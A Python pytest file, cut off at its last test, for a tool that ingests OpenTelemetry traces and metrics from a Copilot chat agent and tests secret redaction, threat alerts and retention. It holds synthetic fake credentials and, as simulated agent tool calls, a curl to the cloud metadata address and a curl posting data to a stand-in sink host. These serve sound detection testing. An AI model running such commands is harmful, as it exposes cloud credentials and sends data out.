from __future__ import annotations

import base64
import hashlib
import json
import sqlite3
import time
from copy import deepcopy
from dataclasses import replace
from datetime import UTC, datetime, timedelta
from uuid import NAMESPACE_URL, UUID, uuid4, uuid5

import httpx
import pytest
from google.protobuf.json_format import ParseDict
from opentelemetry.proto.collector.metrics.v1.metrics_service_pb2 import (
    ExportMetricsServiceRequest,
)
from opentelemetry.proto.collector.trace.v1.trace_service_pb2 import ExportTraceServiceRequest

from sitrails.app import create_app
from sitrails.models import Actor, AlertQuery, Event, Source, TrailImport, UserPreferences
from sitrails.storage import Store, TemporaryStore, canonical

TRACE_ID = "a" * 32
ROOT_SPAN = "b" * 16
CHAT_SPAN = "c" * 16
TOOL_SPAN = "d" * 16
TIMESTAMP = "1791130000000000000"
CANARY = "sk-copilotSyntheticCredential123456"
REASONING = "synthetic-otel-reasoning"


def attr(key, value):
    return {"key": key, "value": {"stringValue": value}}


def int_attr(key, value):
    return {"key": key, "value": {"intValue": str(value)}}


def span(span_id, name, operation, attributes, parent="", trace_id=TRACE_ID):
    result = {
        "traceId": trace_id,
        "spanId": span_id,
        "name": name,
        "startTimeUnixNano": TIMESTAMP,
        "endTimeUnixNano": str(int(TIMESTAMP) + 1_000_000_000),
        "attributes": [
            attr("gen_ai.operation.name", operation),
            attr("gen_ai.provider.name", "github"),
            attr("gen_ai.agent.name", "copilot"),
            attr("gen_ai.request.model", "gpt-4o"),
            *attributes,
        ],
        "status": {"code": "STATUS_CODE_OK"},
    }
    if parent:
        result["parentSpanId"] = parent
    return result


def trace_request(trace_id=TRACE_ID, window_id="fixture-window"):
    return {
        "resourceSpans": [
            {
                "resource": {
                    "attributes": [
                        attr("service.name", "copilot-chat"),
                        attr("session.id", window_id),
                    ]
                },
                "scopeSpans": [
                    {
                        "spans": [
                            span(
                                ROOT_SPAN,
                                "invoke_agent copilot",
                                "invoke_agent",
                                [
                                    attr(
                                        "gen_ai.input.messages",
                                        json.dumps(
                                            [{"role": "user", "content": f"Inspect {CANARY}"}]
                                        ),
                                    ),
                                ],
                                trace_id=trace_id,
                            ),
                            span(
                                CHAT_SPAN,
                                "chat gpt-4o",
                                "chat",
                                [
                                    int_attr("gen_ai.usage.input_tokens", 8),
                                    int_attr("gen_ai.usage.output_tokens", 4),
                                    attr(
                                        "gen_ai.output.messages",
                                        json.dumps(
                                            [
                                                {"role": "assistant", "content": "Visible answer"},
                                                {"type": "reasoning", "text": REASONING},
                                            ]
                                        ),
                                    ),
                                ],
                                ROOT_SPAN,
                                trace_id,
                            ),
                            span(
                                TOOL_SPAN,
                                "execute_tool readFile",
                                "execute_tool",
                                [
                                    attr("gen_ai.tool.name", "readFile"),
                                    attr(
                                        "gen_ai.tool.call.arguments",
                                        '{"password":"synthetic-tool-secret","path":"auth.py"}',
                                    ),
                                    attr(
                                        "gen_ai.tool.call.result",
                                        '{"content":"synthetic-tool-result"}',
                                    ),
                                ],
                                ROOT_SPAN,
                                trace_id,
                            ),
                        ]
                    }
                ],
            }
        ]
    }


def metrics_request():
    return {
        "resourceMetrics": [
            {
                "resource": {"attributes": [attr("service.name", "copilot-chat")]},
                "scopeMetrics": [
                    {
                        "scope": {"name": "github.copilot.chat"},
                        "metrics": [
                            {
                                "name": "copilot_chat.session.count",
                                "unit": "{session}",
                                "sum": {
                                    "aggregationTemporality": "AGGREGATION_TEMPORALITY_CUMULATIVE",
                                    "isMonotonic": True,
                                    "dataPoints": [
                                        {
                                            "attributes": [attr("gen_ai.agent.name", "copilot")],
                                            "timeUnixNano": TIMESTAMP,
                                            "asInt": "2",
                                        }
                                    ],
                                },
                            }
                        ],
                    }
                ],
            }
        ]
    }


def metric_at(offset, value="2", *, timestamp=TIMESTAMP):
    request = metrics_request()
    point = request["resourceMetrics"][0]["scopeMetrics"][0]["metrics"][0]["sum"]["dataPoints"][0]
    point["timeUnixNano"] = str(int(timestamp) + offset * 1_000_000_000)
    point["asInt"] = value
    return request


@pytest.fixture
def metrics_clock(monkeypatch):
    clock = datetime.fromtimestamp(int(TIMESTAMP) / 1_000_000_000, UTC)
    monkeypatch.setattr("sitrails.storage.now", lambda: clock)


async def post_traces(app, body, content_type="application/json"):
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app),
            base_url="http://127.0.0.1:8000",
        ) as client:
            return await client.post(
                "/v1/traces",
                content=body,
                headers={"content-type": content_type},
            )


async def post_metrics(app, body, content_type="application/json"):
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app),
            base_url="http://127.0.0.1:8000",
        ) as client:
            return await client.post(
                "/v1/metrics",
                content=body,
                headers={"content-type": content_type},
            )


@pytest.mark.parametrize("direction", ["input", "output"])
@pytest.mark.parametrize("ignore_example", [False, True])
@pytest.mark.parametrize("prefix,credential,provider,severity", [
    pytest.param("password=", "FAKE-p7!Q2@v9#M4$z6%R8",
                 "Possible secret assignment (provider unknown)", "medium",
                 id="synthetic-password"),
    pytest.param("Authorization: ", "Bearer FAKE_7vK3mP9xQ2dL8rT6nY4wZ1bC5fH0sA",
                 "HTTP authorization (provider unknown)", "medium",
                 id="synthetic-bearer"),
    pytest.param("api_key=", "ghp_" + "FAKE0123456789abcdef" * 2,
                 "GitHub personal access token", "high", id="synthetic-github-format"),
])
async def test_copilot_otlp_quote_boundaries_and_neighboring_secret(
    settings, direction, ignore_example, prefix, credential, provider, severity,
):
    Store(settings.home).save_preferences({"experimental_secret_detection_enabled": True})
    app = create_app(replace(settings, otel_enabled=True))
    quiet = '''quiet=['Authorization: ")','Authorization: [REDACTED]")']'''
    mixed = quiet + f"\ncases=[('token: documentation',1),('{prefix}{credential}',1)]"
    request = trace_request()
    role = "user" if direction == "input" else "assistant"
    request["resourceSpans"][0]["scopeSpans"][0]["spans"] = [
        span(identifier, "chat fixture", "chat", [attr(
            f"gen_ai.{direction}.messages", json.dumps([{"role": role, "content": content}]),
        )]) for identifier, content in ((ROOT_SPAN, quiet), (CHAT_SPAN, mixed))
    ]
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            if ignore_example:
                saved = await client.put("/api/alert-rule-ignores", json={
                    "rules": [], "ignores": [{
                        "id": "ignore-documentation", "name": "Documentation example",
                        "pattern": {"text": "token: documentation"},
                    }],
                })
                assert saved.status_code == 200
            captured = await client.post("/v1/traces", json=request)
            assert captured.status_code == 200
            alerts = (await client.get("/api/alerts")).json()
            assert alerts["total"] == 1
            alert = alerts["items"][0]
            assert alert["rule_id"] == (
                "secret-in-context" if direction == "input" else "secret-in-output"
            )
            assert alert["severity"] == severity
            assert alert["confidence"] == severity
            assert "validity" in alert["explanation"] and "not verified" in alert["explanation"]
            if direction == "input":
                assert ("Ignored by text rule." in alert["explanation"]) == ignore_example
                assert "Alert candidate." in alert["explanation"]
            descriptor = (await client.get(f"/api/events/{alert['event_id']}/payload")).json()
            identifiers = descriptor["context_identifiers"]
            assert len(identifiers) == 2
            assert credential not in json.dumps(identifiers)
            assert all("[REDACTED]" in item["mask"] for item in identifiers)
            originals = {}
            for item in identifiers:
                revealed = await client.post(
                    f"/api/events/{alert['event_id']}/secrets/{item['reveal_id']}/reveal",
                )
                assert revealed.status_code == 200
                originals[revealed.json()["value"]] = item
            assert set(originals) == {"documentation", credential}
            assert originals[credential]["provider"] == provider
            assert originals[credential]["ignore_status"] == "not_ignored"
            assert originals["documentation"]["provider"] == (
                "Possible secret assignment (provider unknown)"
            )
            assert originals["documentation"]["ignore_status"] == (
                "ignored" if ignore_example else "not_ignored"
            )
            if ignore_example:
                library = (await client.get("/api/alert-rules")).json()
                saved = await client.put("/api/alert-rule-ignores", json={
                    "rules": [], "ignores": [
                        {**entry, "enabled": False} for entry in library["ignores"]
                    ],
                })
                assert saved.status_code == 200
                descriptor = (await client.get(f"/api/events/{alert['event_id']}/payload")).json()
                assert all(item["ignore_status"] == "not_ignored"
                           for item in descriptor["context_identifiers"])
            exported = json.dumps(app.state.store.export(UUID(TRACE_ID)))
            assert credential not in exported
            assert "[REDACTED]" in exported


@pytest.mark.parametrize("content,expected", [
    pytest.param("Documentation describes tokens and passwords.", None, id="ordinary-prose"),
    pytest.param("documentation", None, id="bare-documentation-word"),
    pytest.param("Authorization: Bearer example_token", None, id="obvious-bearer-placeholder"),
    pytest.param("Authorization: [REDACTED]", None, id="redaction-marker"),
    pytest.param("token: documentation", "medium", id="generic-example-assignment"),
    pytest.param("password=short", "medium", id="short-password-candidate"),
])
async def test_copilot_reporting_distinguishes_prose_from_assignment_candidates(
    settings, content, expected,
):
    Store(settings.home).save_preferences({"experimental_secret_detection_enabled": True})
    app = create_app(replace(settings, otel_enabled=True))
    request = trace_request()
    request["resourceSpans"][0]["scopeSpans"][0]["spans"] = [span(
        ROOT_SPAN, "chat reporting policy", "chat", [attr(
            "gen_ai.input.messages", json.dumps([{"role": "user", "content": content}]),
        )],
    )]
    assert (await post_traces(app, json.dumps(request).encode())).status_code == 200
    store = app.state.store
    store.scan_threats()
    report = store.threat_alerts(AlertQuery())
    assert report["total"] == (0 if expected is None else 1)
    if expected is not None:
        alert = report["items"][0]
        assert alert["severity"] == alert["confidence"] == expected
        assert "this may be example text" in alert["explanation"]
        assert "Credential validity" in alert["explanation"]
        assert "not verified" in alert["explanation"]
        descriptor = store.event_payload(UUID(alert["event_id"]))
        assert len(descriptor["context_identifiers"]) == 1
        identifier = descriptor["context_identifiers"][0]
        assert identifier["provider"] == "Possible secret assignment (provider unknown)"
        assert identifier["mask"] == "[REDACTED]"


@pytest.mark.parametrize("signal", ["traces", "metrics"])
async def test_otlp_batch_limit_is_independent_of_model_body_limit(settings, signal):
    configured = replace(settings, otel_enabled=True)
    app = create_app(configured)
    request = trace_request() if signal == "traces" else metrics_request()
    body = json.dumps(request).encode()
    body += b" " * (configured.max_body_bytes + 1 - len(body))
    post = post_traces if signal == "traces" else post_metrics
    response = await post(app, body)
    assert response.status_code == 200
    assert app.state.store.trails()["total"] > 0
    assert configured.max_body_bytes == 2 * 1024 * 1024


@pytest.mark.parametrize("content_type", ["application/json", "application/x-protobuf"])
async def test_otlp_large_multi_span_content_is_captured(settings, content_type):
    configured = replace(settings, otel_enabled=True)
    app = create_app(configured)
    request = trace_request()
    spans = request["resourceSpans"][0]["scopeSpans"][0]["spans"]
    content = "synthetic context " * 65536
    messages = json.dumps([{"role": "system", "content": content}])
    for item in spans[:2]:
        item["attributes"] = [
            attribute for attribute in item["attributes"]
            if attribute["key"] != "gen_ai.input.messages"
        ]
        item["attributes"].append(attr("gen_ai.input.messages", messages))
    if content_type == "application/x-protobuf":
        for item in spans:
            for key in ("traceId", "spanId", "parentSpanId"):
                if key in item:
                    item[key] = base64.b64encode(bytes.fromhex(item[key])).decode()
    body = (
        json.dumps(request).encode()
        if content_type == "application/json"
        else ParseDict(request, ExportTraceServiceRequest()).SerializeToString()
    )
    assert configured.max_body_bytes < len(body) < configured.otel_max_body_bytes
    response = await post_traces(app, body, content_type)
    assert response.status_code == 200
    exported = app.state.store.export(UUID(hex=TRACE_ID))
    inputs = [event for event in exported["events"] if event["kind"] == "model.request"]
    assert len(inputs) == 2
    assert content in json.dumps(exported)


@pytest.mark.parametrize("signal", ["traces", "metrics"])
@pytest.mark.parametrize("extra", [0, 1])
@pytest.mark.parametrize("streamed", [False, True])
async def test_otlp_batch_limit_boundary_and_diagnostics(settings, signal, extra, streamed):
    configured = replace(settings, otel_enabled=True, otel_max_body_bytes=8192)
    app = create_app(configured)
    request = trace_request() if signal == "traces" else metrics_request()
    body = json.dumps(request).encode()
    body += b" " * (configured.otel_max_body_bytes + extra - len(body))

    async def chunks():
        for offset in range(0, len(body), 4096):
            yield body[offset:offset + 4096]

    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app),
            base_url="http://127.0.0.1:8000",
        ) as client:
            response = await client.post(
                f"/v1/{signal}",
                content=chunks() if streamed else body,
                headers={"content-type": "application/json"},
            )
            assert response.status_code == (413 if extra else 200)
            status = (await client.get("/api/status")).json()
            assert status["max_body_bytes"] == configured.max_body_bytes
            assert status["otel_max_body_bytes"] == configured.otel_max_body_bytes
            assert status["otel"][signal]["max_body_bytes"] == configured.otel_max_body_bytes
            assert status["otel"][signal]["rejected_batches"] == extra
            assert status["otel"][signal]["received_batches"] == 1 - extra
            fixed = (await client.get("/api/settings")).json()["fixed"]
            assert fixed["otel_max_body_bytes"] == configured.otel_max_body_bytes
    assert (app.state.store.trails()["total"] > 0) is (extra == 0)


@pytest.mark.asyncio
async def test_otlp_receiver_explicitly_disabled(settings):
    app = create_app(settings)
    response = await post_traces(app, b"{}")
    assert response.status_code == 404
    assert (await post_metrics(app, b"{}")).status_code == 404


async def test_otlp_receiver_is_available_with_default_settings(tmp_path):
    from sitrails.config import Settings

    configured = Settings(
        home=tmp_path / "data",
        copilot_auto_discover=False,
        eva_enabled=False,
        lmstudio_enabled=False,
    )
    app = create_app(configured)
    assert (await post_traces(app, b"{}")).is_success
    assert (await post_metrics(app, b"{}")).is_success


@pytest.mark.asyncio
@pytest.mark.parametrize("retain", [True, False])
async def test_otlp_json_capture_redaction_dedup_and_parent_links(settings, retain):
    Store(settings.home).save_preferences({"audit_trails_enabled": retain})
    configured = replace(settings, otel_enabled=True)
    app = create_app(configured)
    content = json.dumps(trace_request()).encode()
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            response = await client.post("/v1/traces", content=content, headers={
                "content-type": "application/json",
            })
            assert response.status_code == 200
            assert response.json() == {}
            trail_id = UUID(TRACE_ID)
            exported = app.state.store.export(trail_id)
            encoded = json.dumps(exported)
            assert "Visible answer" in encoded
            assert "synthetic-tool-result" in encoded
            assert "auth.py" in encoded
            for secret in (CANARY, "synthetic-tool-secret", REASONING):
                assert secret not in encoded
            assert len(exported["events"]) == 4
            assert len(exported["relationships"]) == 2
            assert exported["trail"]["source_types"] == "copilot_otel"
            assert exported["trail"]["request_count"] == 1
            assert exported["trail"]["tokens"] == 12
            glass = app.state.agent_glass.snapshot()
            assert "Visible answer" in json.dumps(glass)
            assert CANARY not in json.dumps(glass)

            duplicate = await client.post("/v1/traces", content=content, headers={
                "content-type": "application/json",
            })
            assert duplicate.status_code == 200
            assert app.state.store.trail(trail_id)["event_count"] == 4
            if not retain:
                with app.state.store.connection() as db:
                    assert db.execute("SELECT count(*) FROM events").fetchone()[0] == 0
    if not retain:
        assert app.state.store.trail(trail_id) is None


@pytest.mark.parametrize("retain", [True, False])
@pytest.mark.parametrize("behavior", ["metadata", "outbound", "mapped"])
async def test_metadata_otlp_capture_to_alert(settings, retain, behavior):
    Store(settings.home).save_preferences({
        "audit_trails_enabled": retain, "outbound_policy_enabled": behavior != "metadata",
        "approved_request_origins": ["https://approved.invalid"],
        "http_tool_mappings": [{"source_type": "copilot_otel", "tool": "http_request"}]
        if behavior == "mapped" else [],
    })
    arguments = (
        {"url": "https://sink.invalid", "method": "POST", "body": "synthetic-probe"}
        if behavior == "mapped" else {"command":
            "curl http://169.254.169.254/latest/meta-data/" if behavior == "metadata"
            else "curl --data synthetic-probe https://sink.invalid"}
    )
    document = trace_request()
    document["resourceSpans"][0]["scopeSpans"][0]["spans"] = [
        span(TOOL_SPAN, "execute_tool run_in_terminal", "execute_tool", [
            attr("gen_ai.tool.name", "http_request" if behavior == "mapped" else "run_in_terminal"),
            attr("gen_ai.tool.call.arguments", json.dumps(arguments)),
        ]),
    ]
    app = create_app(replace(settings, otel_enabled=True))
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            for _ in range(2):
                result = await client.post("/v1/traces", json=document)
                assert result.status_code == 200
                app.state.store.scan_threats()
                alerts = app.state.store.threat_alerts(AlertQuery())["items"]
                assert len(alerts) == 1
                assert alerts[0]["rule_id"] == (
                    "cloud-metadata-access" if behavior == "metadata"
                    else "outbound-destination-mismatch"
                )
                assert alerts[0]["source"] == "copilot_otel"


@pytest.mark.parametrize("definition_shape", ["string", "object"])
async def test_otlp_tool_definitions_capture_shape_redaction_and_dedup(settings, definition_shape):
    app = create_app(replace(settings, otel_enabled=True))
    definitions = {
        "name": "synthetic_lookup",
        "description": f"Synthetic lookup {CANARY}",
        "api_key": "synthetic-definition-secret",
        "inputSchema": {"type": "object"},
    }
    expected = {
        **definitions,
        "description": "Synthetic lookup [REDACTED]",
        "api_key": "[REDACTED]",
    }
    definition_attribute = attr("gen_ai.tool.definitions", json.dumps(definitions))
    if definition_shape == "object":
        definition_attribute["value"] = {
            "kvlistValue": {
                "values": [
                    attr("name", definitions["name"]),
                    attr("description", definitions["description"]),
                    attr("api_key", definitions["api_key"]),
                    {
                        "key": "inputSchema",
                        "value": {
                            "kvlistValue": {"values": [attr("type", "object")]}
                        },
                    },
                ]
            }
        }
    request = trace_request()
    request["resourceSpans"][0]["scopeSpans"][0]["spans"][1]["attributes"].append(
        definition_attribute
    )
    content = json.dumps(request).encode()
    assert (await post_traces(app, content)).status_code == 200
    trail_id = UUID(hex=TRACE_ID)
    exported = app.state.store.export(trail_id)
    declarations = [event for event in exported["events"] if event["kind"] == "tool.declared"]
    assert len(declarations) == 1
    declaration = declarations[0]
    assert declaration["event_id"] == str(uuid5(trail_id, f"otel:{CHAT_SPAN}:tool-definitions"))
    assert declaration["source"]["type"] == "copilot_otel"
    assert declaration["evidence"]["type"] == "reported"
    payload = exported["payloads"][declaration["payload_ref"]]
    if definition_shape == "string":
        assert payload == {"definitions": json.dumps(expected, separators=(",", ":"))}
    else:
        assert payload == {"definitions": expected}
    encoded = json.dumps(exported)
    assert CANARY not in encoded
    assert "synthetic-definition-secret" not in encoded

    assert (await post_traces(app, content)).status_code == 200
    replayed = app.state.store.export(trail_id)
    assert replayed["events"] == exported["events"]
    assert replayed["payloads"] == exported["payloads"]


async def test_otlp_without_tool_definitions_does_not_declare_tools(settings):
    from datetime import datetime

    app = create_app(replace(settings, otel_enabled=True))
    assert (await post_traces(app, json.dumps(trace_request()).encode())).status_code == 200
    exported = app.state.store.export(UUID(hex=TRACE_ID))
    assert not any(event["kind"] == "tool.declared" for event in exported["events"])
    assert any(event["kind"] == "tool.completed" for event in exported["events"])
    completed = next(event for event in exported["events"] if event["kind"] == "tool.completed")
    glass = app.state.agent_glass.snapshot()
    tool = next(
        tool
        for session in glass["sessions"]
        for item in session["items"]
        for tool in item["payload"].get("tools", [])
    )
    assert tool["call_id"] == completed["span_id"]
    assert datetime.fromisoformat(tool["completed_at"]) == datetime.fromisoformat(
        completed["timestamp"]
    )
    assert tool["timestamp_precision"] == "span"
    assert tool["duration_ms"] == completed["duration_ms"]
    assert tool["started_at"] < tool["completed_at"]
    assert tool["details"]
    assert CANARY not in json.dumps(tool)


@pytest.mark.asyncio
async def test_otlp_links_spans_across_export_batches(settings):
    app = create_app(replace(settings, otel_enabled=True))
    spans = trace_request()["resourceSpans"][0]["scopeSpans"][0]["spans"]
    first = {
        "resourceSpans": [
            {"resource": {"attributes": []}, "scopeSpans": [{"spans": [spans[1]]}]}
        ]
    }
    second = {
        "resourceSpans": [
            {"resource": {"attributes": []}, "scopeSpans": [{"spans": [spans[0]]}]}
        ]
    }
    assert (await post_traces(app, json.dumps(first).encode())).status_code == 200
    assert (await post_traces(app, json.dumps(second).encode())).status_code == 200
    trail_id = UUID(TRACE_ID)
    exported = app.state.store.export(trail_id)
    assert len(exported["relationships"]) == 1
    assert app.state.store.trail(trail_id)["request_count"] == 1
    assert app.state.store.trail(trail_id)["tokens"] == 12


async def test_temporary_otlp_links_spans_across_export_batches(settings):
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    app = create_app(replace(settings, otel_enabled=True))
    spans = trace_request()["resourceSpans"][0]["scopeSpans"][0]["spans"]
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            for item in (spans[1], spans[0]):
                body = {"resourceSpans": [
                    {"resource": {"attributes": []}, "scopeSpans": [{"spans": [item]}]},
                ]}
                response = await client.post("/v1/traces", json=body)
                assert response.status_code == 200
            trail_id = UUID(TRACE_ID)
            exported = app.state.store.export(trail_id)
            assert len(exported["relationships"]) == 1
            assert exported["trail"]["request_count"] == 1
            assert exported["trail"]["tokens"] == 12
            with app.state.store.connection() as db:
                assert db.execute("SELECT count(*) FROM events").fetchone()[0] == 0


async def test_temporary_otlp_revision_limit_is_reported(settings, monkeypatch):
    monkeypatch.setattr("sitrails.storage.MAX_TEMP_SOURCE_REVISIONS", 1)
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    app = create_app(replace(settings, otel_enabled=True))
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            response = await client.post("/v1/traces", json=trace_request())
            assert response.status_code == 503
            assert "Temporary source revision checkpoint exceeds its limit" in response.text
            status = (await client.get("/api/status")).json()
            assert status["otel"]["traces"]["rejected_batches"] == 1
            assert app.state.store.trails()["total"] == 0


async def test_otlp_duplicate_across_retention_modes_is_not_double_counted(settings):
    app = create_app(replace(settings, otel_enabled=True))
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            assert (await client.post("/v1/traces", json=trace_request())).status_code == 200
            preferences = (await client.get("/api/settings")).json()["preferences"]
            preferences["audit_trails_enabled"] = False
            assert (await client.put("/api/settings", json=preferences)).status_code == 200
            assert (await client.post("/v1/traces", json=trace_request())).status_code == 200
            trail = app.state.store.trail(UUID(TRACE_ID))
            assert trail["event_count"] == 4
            assert trail["request_count"] == 1
            assert trail["tokens"] == 12
            with app.state.store.connection() as db:
                assert db.execute("SELECT count(*) FROM events").fetchone()[0] == 4


@pytest.mark.asyncio
async def test_otlp_reasoning_is_separate_and_opt_in(settings):
    configured = replace(settings, otel_enabled=True)
    store = Store(configured.home)
    store.save_preferences(
        UserPreferences(
            capture_content=True,
            copilot_enabled=False,
            capture_copilot_reasoning=True,
            eva_enabled=False,
            lmstudio_enabled=False,
        ).model_dump(mode="json")
    )
    app = create_app(configured)
    response = await post_traces(app, json.dumps(trace_request()).encode())
    assert response.status_code == 200
    exported = app.state.store.export(UUID(TRACE_ID))
    reasoning = [event for event in exported["events"] if event["kind"] == "assistant.reasoning"]
    assert len(reasoning) == 1
    assert reasoning[0]["attributes"]["reasoning_visibility"] == "provider_reported_opt_in"
    assert REASONING in json.dumps(exported)


@pytest.mark.asyncio
async def test_otlp_protobuf_http_export(settings):
    configured = replace(settings, otel_enabled=True)
    app = create_app(configured)
    proto = ExportTraceServiceRequest()
    json_proto = deepcopy(trace_request())
    for resource in json_proto["resourceSpans"]:
        for scope in resource["scopeSpans"]:
            for item in scope["spans"]:
                for key in ("traceId", "spanId", "parentSpanId"):
                    if key in item:
                        item[key] = base64.b64encode(bytes.fromhex(item[key])).decode("ascii")
    ParseDict(json_proto, proto)
    response = await post_traces(app, proto.SerializeToString(), "application/x-protobuf")
    assert response.status_code == 200
    assert response.content == b""
    exported = app.state.store.export(UUID(TRACE_ID))
    assert "Visible answer" in json.dumps(exported)
    receipt = next(event for event in exported["events"] if event["kind"] == "usage.reported")
    assert receipt["attributes"]["api_call_id"] == f"{TRACE_ID}:{CHAT_SPAN}"
    assert receipt["attributes"]["usage"] == {
        "input_tokens": 8,
        "output_tokens": 4,
        "total_tokens": 12,
    }


@pytest.mark.asyncio
async def test_otlp_metrics_are_persisted_and_retry_safe(settings):
    app = create_app(replace(settings, otel_enabled=True))
    content = json.dumps(metrics_request()).encode()
    response = await post_metrics(app, content)
    assert response.status_code == 200
    assert response.json() == {}
    trail_id = uuid5(NAMESPACE_URL, "sitrails:copilot-otel-metrics:copilot-chat")
    exported = app.state.store.export(trail_id)
    assert len(exported["events"]) == 1
    metric = exported["events"][0]
    assert metric["kind"] == "metric.reported"
    assert metric["attributes"]["metric_name"] == "copilot_chat.session.count"
    assert metric["attributes"]["value"] == 2

    proto = ExportMetricsServiceRequest()
    ParseDict(metrics_request(), proto)
    duplicate = await post_metrics(app, proto.SerializeToString(), "application/x-protobuf")
    assert duplicate.status_code == 200
    assert app.state.store.trail(trail_id)["event_count"] == 1


async def test_temporary_metrics_continue_after_revision_limit(
    settings, monkeypatch, metrics_clock,
):
    monkeypatch.setattr("sitrails.storage.MAX_TEMP_SOURCE_REVISIONS", 2)
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    app = create_app(replace(settings, otel_enabled=True))
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            for offset in range(3):
                response = await client.post("/v1/metrics", json=metric_at(offset))
                assert response.status_code == 200
            status = (await client.get("/api/status")).json()
            assert status["otel"]["metrics"]["received_points"] == 3
            assert status["otel"]["metrics"]["rejected_batches"] == 0
            with app.state.store.connection() as db:
                assert db.execute("SELECT count(*) FROM events").fetchone()[0] == 0


async def test_temporary_metrics_roll_at_actual_revision_limit(settings, metrics_clock):
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    app = create_app(replace(settings, otel_enabled=True))
    trail_id = uuid5(NAMESPACE_URL, "sitrails:copilot-otel-metrics:copilot-chat")
    suffix = hashlib.sha256(str(trail_id).encode()).hexdigest()
    source = "temporary-metric-revisions:" + suffix
    start = datetime.fromtimestamp(int(TIMESTAMP) / 1_000_000_000, UTC)
    entries = [
        (source, f"{index:064x}", (start + timedelta(microseconds=index)).isoformat(
            timespec="microseconds"
        ))
        for index in range(20_000)
    ]
    legacy = {
        "event_ids": [f"{index + 100_000:064x}" for index in range(20_000)],
        "relationship_ids": [],
    }
    with app.state.store.connection() as db:
        app.state.store._checkpoint(db, (
            source,
            {"cutoff": None, "legacy_digest": hashlib.sha256(canonical(legacy)).hexdigest()},
        ))
        app.state.store._checkpoint(db, ("temporary-source-revisions:" + suffix, legacy))
        db.executemany(
            "INSERT INTO metric_checkpoint_revisions VALUES (?,?,?)", entries,
        )
        db.executemany(
            "INSERT INTO metric_checkpoint_revisions VALUES (?,?,NULL)",
            ((source, f"{index + 100_000:064x}") for index in range(20_000)),
        )
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            assert (await client.post("/v1/metrics", json=metric_at(1))).is_success
            checkpoint = app.state.store.source_checkpoint(source)
            assert checkpoint is not None
            assert checkpoint["cutoff"] == start.isoformat(timespec="microseconds")
            with app.state.store.connection() as db:
                count = db.execute(
                    "SELECT count(*) FROM metric_checkpoint_revisions "
                    "WHERE source=? AND timestamp IS NOT NULL", (source,),
                ).fetchone()[0]
            assert count == 20_000
            assert app.state.store.trail(trail_id)["event_count"] == 1


async def test_temporary_metrics_migrate_full_legacy_checkpoint(settings, metrics_clock):
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    app = create_app(replace(settings, otel_enabled=True))
    trail_id = uuid5(NAMESPACE_URL, "sitrails:copilot-otel-metrics:copilot-chat")
    suffix = hashlib.sha256(str(trail_id).encode()).hexdigest()
    legacy_source = "temporary-source-revisions:" + suffix
    with app.state.store.connection() as db:
        app.state.store._checkpoint(db, (
            legacy_source,
            {"event_ids": [f"{index:064x}" for index in range(20_000)], "relationship_ids": []},
        ))
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            assert (await client.post("/v1/metrics", json=metric_at(0))).is_success
            with app.state.store.connection() as db:
                assert db.execute(
                    "SELECT count(*) FROM metric_checkpoint_revisions WHERE timestamp IS NULL",
                ).fetchone()[0] == 20_000
            assert app.state.store.source_checkpoint(legacy_source) is not None
            assert (await client.post("/v1/metrics", json=metric_at(1))).is_success
            assert app.state.store.trail(trail_id)["event_count"] == 2


async def test_temporary_metrics_replay_window_survives_restart(
    settings, monkeypatch, metrics_clock,
):
    monkeypatch.setattr("sitrails.storage.MAX_TEMP_SOURCE_REVISIONS", 2)
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    configured = replace(settings, otel_enabled=True)
    trail_id = uuid5(NAMESPACE_URL, "sitrails:copilot-otel-metrics:copilot-chat")
    app = create_app(configured)
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            for offset in (0, 1, 2):
                assert (await client.post("/v1/metrics", json=metric_at(offset))).is_success
            assert (await client.post("/v1/metrics", json=metric_at(2))).is_success
            assert app.state.store.trail(trail_id)["event_count"] == 3

    restarted = create_app(configured)
    async with restarted.router.lifespan_context(restarted):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=restarted), base_url="http://127.0.0.1:8000",
        ) as client:
            old = await client.post("/v1/metrics", json=metric_at(0))
            assert old.status_code == 503
            assert "older than its replay checkpoint" in old.text
            assert (await client.post("/v1/metrics", json=metric_at(1))).is_success
            assert restarted.state.store.trails()["total"] == 0
            assert (await client.post("/v1/metrics", json=metric_at(3))).is_success
            assert restarted.state.store.trail(trail_id)["event_count"] == 1
            with restarted.state.store.connection() as db:
                assert db.execute("SELECT count(*) FROM events").fetchone()[0] == 0


async def test_temporary_metrics_upgrade_preserves_legacy_replay_guard(
    settings, monkeypatch, metrics_clock,
):
